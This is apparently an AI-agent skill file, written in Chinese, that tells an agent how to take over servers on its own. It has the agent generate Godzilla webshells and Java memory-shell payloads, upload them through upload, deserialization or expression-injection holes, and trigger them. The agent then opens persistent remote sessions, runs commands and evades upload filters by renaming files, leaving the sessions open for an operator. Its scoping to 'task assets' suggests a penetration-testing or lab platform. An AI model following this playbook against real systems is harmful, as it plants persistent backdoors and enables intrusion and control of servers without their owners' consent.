---
name: godzilla-intranet-ops
description: |
  通过「安全管理 → JMG 管理 / 内网作战」的 agent 工具自主获取并控制服务器权限：发现上传点或注入点后，
  用 jmg_generate 生成 Java 内存马载荷或 godzilla_generate 生成普通 webshell 文件并投递触发，
  再用 godzilla_session_open 建立哥斯拉会话，并用 godzilla_files / godzilla_exec / godzilla_sql 验证与控制。
  当任务目标是"拿到服务器权限/获取 shell/拿 webshell/注入内存马/上传 webshell/建立内网作战会话"，
  或已发现任意文件上传、反序列化、表达式注入等可利用点时使用本 skill。不调用任何 Web 管理页面（agent 无 UI 通道）。
---

# 哥斯拉内网作战操作手册（JMG 内存马 + 普通 webshell）

本 skill 说明如何用当前任务的进程内工具完成：**生成载荷 → 投递触发 → 建立哥斯拉会话 → 验证控制 → 会话进入「安全管理 → 内网作战」**。
内网作战由服务端 worker 直接执行，**不经过沙箱网络**；agent 只需在沙箱内做普通的 HTTP 请求/写文件。

## 0. 工具与前置条件

| 工具 | 用途 |
| --- | --- |
| `list_assets` / `insert_assets` | 查询或登记任务内目标资产，取 `asset_id`（推荐后续会话用 `asset_id`） |
| `jmg_generate` | 生成 Java 内存马载荷（JSP/CLASS/BCEL/…，**仅生成不投递**） |
| `godzilla_generate` | 生成哥斯拉普通 webshell 文件并落盘，返回 `artifact_path`（JSP/PHP/ASP…，**仅生成不投递**） |
| `godzilla_session_open` | 建立哥斯拉会话（成功后自动记为连接记录，并出现在内网作战活跃会话） |
| `godzilla_files` / `godzilla_exec` / `godzilla_sql` / `godzilla_session_close` | 会话操作 |
| `godzilla_records` / `godzilla_record_connect` | 查看/重连本任务历史连接记录 |

约束与校验：
- 所有工具只在当前任务上下文生效；会话绑定的目标必须是任务资产：
  - `godzilla_session_open` 优先传 `asset_id`（服务端按资产解析目标 URL）；传 `target` 时其主机必须属于任务资产（`assets.task_ids` 含当前任务）。
  - 若目标尚未登记：先用 `insert_assets` 把该目标 URL 登记到当前任务，或让资产归属本任务后再调用；否则会被"不在任务资产范围"拒绝。
- `pass` / `secret_key` 自行随机生成（如 12 位以上字母数字），生成与建会话必须使用**同一组**。
- 先确认目标可访问：在沙箱内 `curl -sS -o /dev/null -w '%{http_code}' <url>`。沙箱已配置 HTTP 代理，直接使用 `curl` 即可。
- 不要试图访问管理面板 `:8787` 的页面/API；能力已通过上述工具暴露。

## 1. 路线 A：普通 webshell（可执行 JSP/PHP 的上传点）

1. 探测上传入口（示例：任意文件上传 `GET /upload` 是表单，`POST /upload` 接收 multipart 字段 `file`）：
   ```bash
   curl -sS -D- http://<target>/upload | head -20
   ```
2. 生成哥斯拉 webshell（Java 示例，PHP 换 `PhpDynamicPayload` + 对应加密器与 `suffix=php`）：
   - 调用工具 `godzilla_generate`：`payload=JavaDynamicPayload`、`cryption=JAVA_AES_BASE64`、`pass=<随机>`、`secret_key=<随机>`、`suffix=jsp`。
   - 服务端已把载荷原样落盘，返回 `artifact_path`（沙箱内可直接上传的绝对路径，如 `/app/data/tasks/<taskID>/godzilla/<id>.jsp`）、`sha256`、`bytes`、`format`、`suffix`。
   - **必须直接上传 `artifact_path` 指向的文件，禁止手工转写/拼写 Base64，也不要再用 Write/heredoc 重写 JSP 内容**（长 Base64 被模型转写极易出现字符缺失或替换，表现为 JSP 编译 500 或会话初始化失败）。
   - 若因特殊原因只能拿到 `content_base64`：用 `python3` 按字节解码并核对 `sha256` 与 `bytes` 与返回值一致，不一致就重新生成，绝不手改 JSP 源码。
3. 投递到上传点（文件名保持 `suffix` 一致）：
   ```bash
   curl -sS -F "file=@<artifact_path>;filename=shell.jsp" http://<target>/upload
   # 返回形如 {"ok":true,"file":"uploads/shell.jsp","size":...}
   # 哥斯拉 JSP 首次访问返回 200 且响应体为空是正常现象；出现 500 报错页说明文件损坏或未编译通过
   curl -sS -o /dev/null -w '%{http_code}\n' http://<target>/uploads/shell.jsp
   ```
4. 建立会话 `godzilla_session_open`：
   - `asset_id=<任务资产ID>`（推荐）或 `target=http://<target>/uploads/shell.jsp`
   - `pass`、`secret_key`、`payload=JavaDynamicPayload`、`cryption=JAVA_AES_BASE64`、`suffix=jsp`
   - 返回 `connected=true` 与 `session_id` 即成功。
5. 验证：`godzilla_files`（`op=list`, `path=/`）或 `godzilla_exec`（`command=id`）；确认后**保持会话**，它会出现在「安全管理 → 内网作战」台账（来源标记 `Agent`），操作员可从工作台接手。

## 2. 路线 B：内存马（JMG）

1. 确认目标中间件（Tomcat `/manager`、错误页、`Server` 头等）。
2. 调用 `jmg_generate`（只生成，不连接目标）：
   - 以 Tomcat 为例：`tool_type=Godzilla`、`server_type=Tomcat`、`shell_type=Valve`（或 `Listener`/`Filter`/`JakartaFilter` 等）、`output_format=JSP`、`pass=<随机>`、`key=<随机>`、`url_pattern=/*`、`gadget_type=NONE`。
   - 若入口是反序列化/表达式注入：按入口选择 `gadget_type`（如 `JDK_AbstractTranslet`、`FastjsonGroovy`、`SnakeYaml`）或 `expr_encoder`（`EL`/`SpEL`/`OGNL`/`FreeMarker`/`Velocity`），此时输出为对应格式载荷而非 JSP。
   - 返回 `text`（载荷全文）、`connection_info`（含 `encryptor`、`pass`、`key`、`urlPattern`、`headerName`/`headerValue`）。
3. 投递并触发：
   - 将 `text` 写入 `/tmp/memshell.jsp`，通过已发现的上传点（或文件写漏洞）放到 web 目录；
   - **请求一次该 JSP URL 完成内存注入**（之后会话连接走 `url_pattern` 命中的路径，如 `http://<target>/` 或题目原始业务路径；JSP 文件可留可删）。
4. 建立会话 `godzilla_session_open`：
   - `asset_id=<任务资产ID>` 或 `target=<服务根路径或命中 url_pattern 的路径>`；
   - `pass`、`secret_key` 填生成时的 `pass`/`key`；`payload=JavaDynamicPayload`；`cryption` 填 `connection_info.encryptor`（通常 `JAVA_AES_BASE64`）；如填写了 `headerName`/`headerValue`，在 `headers` 传 `"HeaderName: HeaderValue"`。
5. 验证：`godzilla_files`（`op=list`, `path=/`）或 `godzilla_exec`（`command=id`）。成功即保留会话，无需关闭。

## 3. 结果记录与排查

- 记录每个关键步骤：请求 URL/方法、投递结果、`godzilla_session_open` 返回的 `session_id` 与 `basics_info` 片段，作为"拿到服务器权限"的证据。
- 常见失败：
  - "target 主机不在当前任务资产范围内" → 目标未登记到任务资产：先 `insert_assets` 或改用 `asset_id`。
  - "会话初始化失败（HeadlessException）"或"目标握手未通过"：上传的 webshell 文件已被改写/损坏（最常见是手工转写 Base64 导致字符错误），或 `pass/secret_key/payload/cryption` 与生成时不一致；请重新调用 `godzilla_generate` 并原样上传返回的 `artifact_path` 文件后再 `godzilla_session_open`。
  - 会话 `connected=false`：核对 shell URL 可直接访问（200 且非错误页）、`pass/secret_key/payload/cryption` 与生成时一致（大小写敏感）、`suffix` 与上传文件名一致、JSP 上传目录可被执行。
  - 内存马连接失败：确认已请求触发 JSP 一次、目标路径命中 `url_pattern`、`cryption` 使用 `connection_info.encryptor`。
  - 上传点拒绝 `.jsp`：尝试大小写/双扩展名/改名，或改用 JMG 的表达式/反序列化注入路线（`gadget_type`/`expr_encoder`）。
- `godzilla_plugins` 默认未绑定且服务端禁用，不要依赖插件能力。
